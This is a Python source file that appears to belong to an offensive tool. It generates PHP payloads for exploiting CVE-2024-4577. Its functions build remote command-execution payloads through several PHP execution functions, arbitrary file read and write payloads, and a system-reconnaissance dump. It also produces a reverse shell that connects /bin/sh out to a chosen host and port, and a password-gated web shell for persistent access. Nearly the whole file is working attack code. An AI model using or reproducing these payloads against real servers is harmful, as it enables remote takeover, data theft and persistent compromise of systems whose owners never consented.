"""Payload generators for CVE-2024-4577 exploitation."""

from enum import Enum


class PayloadType(Enum):
    SYSTEM = "system"
    PASSTHRU = "passthru"
    SHELL_EXEC = "shell_exec"
    PROC_OPEN = "proc_open"
    POPEN = "popen"
    EXEC = "exec"


def _escape_php(cmd: str) -> str:
    return cmd.replace("\\", "\\\\").replace("'", "\\'")


class PayloadFactory:
    @staticmethod
    def command(cmd: str, payload_type: PayloadType = PayloadType.SYSTEM) -> str:
        safe_cmd = _escape_php(cmd)
        generators = {
            PayloadType.SYSTEM: lambda c: f"<?php system('{c}'); ?>",
            PayloadType.PASSTHRU: lambda c: f"<?php passthru('{c}'); ?>",
            PayloadType.SHELL_EXEC: lambda c: f"<?php echo shell_exec('{c}'); ?>",
            PayloadType.EXEC: lambda c: f"<?php exec('{c}', $o); echo implode(\"\\n\", $o); ?>",
            PayloadType.POPEN: lambda c: (
                f"<?php $h=popen('{c}','r'); echo fread($h,1048576); pclose($h); ?>"
            ),
            PayloadType.PROC_OPEN: lambda c: (
                "<?php $p=proc_open('" + c + "', "
                "[1=>['pipe','w'],2=>['pipe','w']], $pipes); "
                "echo stream_get_contents($pipes[1]); "
                "echo stream_get_contents($pipes[2]); "
                "proc_close($p); ?>"
            ),
        }
        return generators[payload_type](safe_cmd)

    @staticmethod
    def phpinfo() -> str:
        return "<?php phpinfo(); ?>"

    @staticmethod
    def sysinfo() -> str:
        return """<?php
echo "=== System Info ===\\n";
echo "OS: " . php_uname() . "\\n";
echo "PHP: " . phpversion() . "\\n";
echo "SAPI: " . php_sapi_name() . "\\n";
echo "User: " . get_current_user() . "\\n";
echo "CWD: " . getcwd() . "\\n";
echo "Disabled: " . ini_get('disable_functions') . "\\n";
echo "Doc Root: " . $_SERVER['DOCUMENT_ROOT'] . "\\n";
?>"""

    @staticmethod
    def file_read(path: str) -> str:
        safe_path = _escape_php(path)
        return f"<?php echo file_get_contents('{safe_path}'); ?>"

    @staticmethod
    def file_write(path: str, content: str) -> str:
        safe_path = _escape_php(path)
        safe_content = _escape_php(content)
        return (
            f"<?php file_put_contents('{safe_path}', '{safe_content}'); "
            f"echo file_exists('{safe_path}') ? 'OK' : 'FAIL'; ?>"
        )

    @staticmethod
    def reverse_shell(host: str, port: int) -> str:
        return f"""<?php
$sock=fsockopen("{host}",{port});
$proc=proc_open("/bin/sh",
    array(0=>$sock,1=>$sock,2=>$sock), $pipes);
?>"""

    @staticmethod
    def webshell(password: str) -> str:
        safe_pw = _escape_php(password)
        return f"""<?php
if($_POST['k']!=='{safe_pw}') die('Access Denied');
echo "<pre>".shell_exec($_POST['c'])."</pre>";
?>"""

    @staticmethod
    def check_probe() -> str:
        return '<?php echo "P2S_" . md5("php2shell") . "_S2P"; ?>'

    @staticmethod
    def check_marker() -> str:
        import hashlib
        return "P2S_" + hashlib.md5(b"php2shell").hexdigest() + "_S2P"
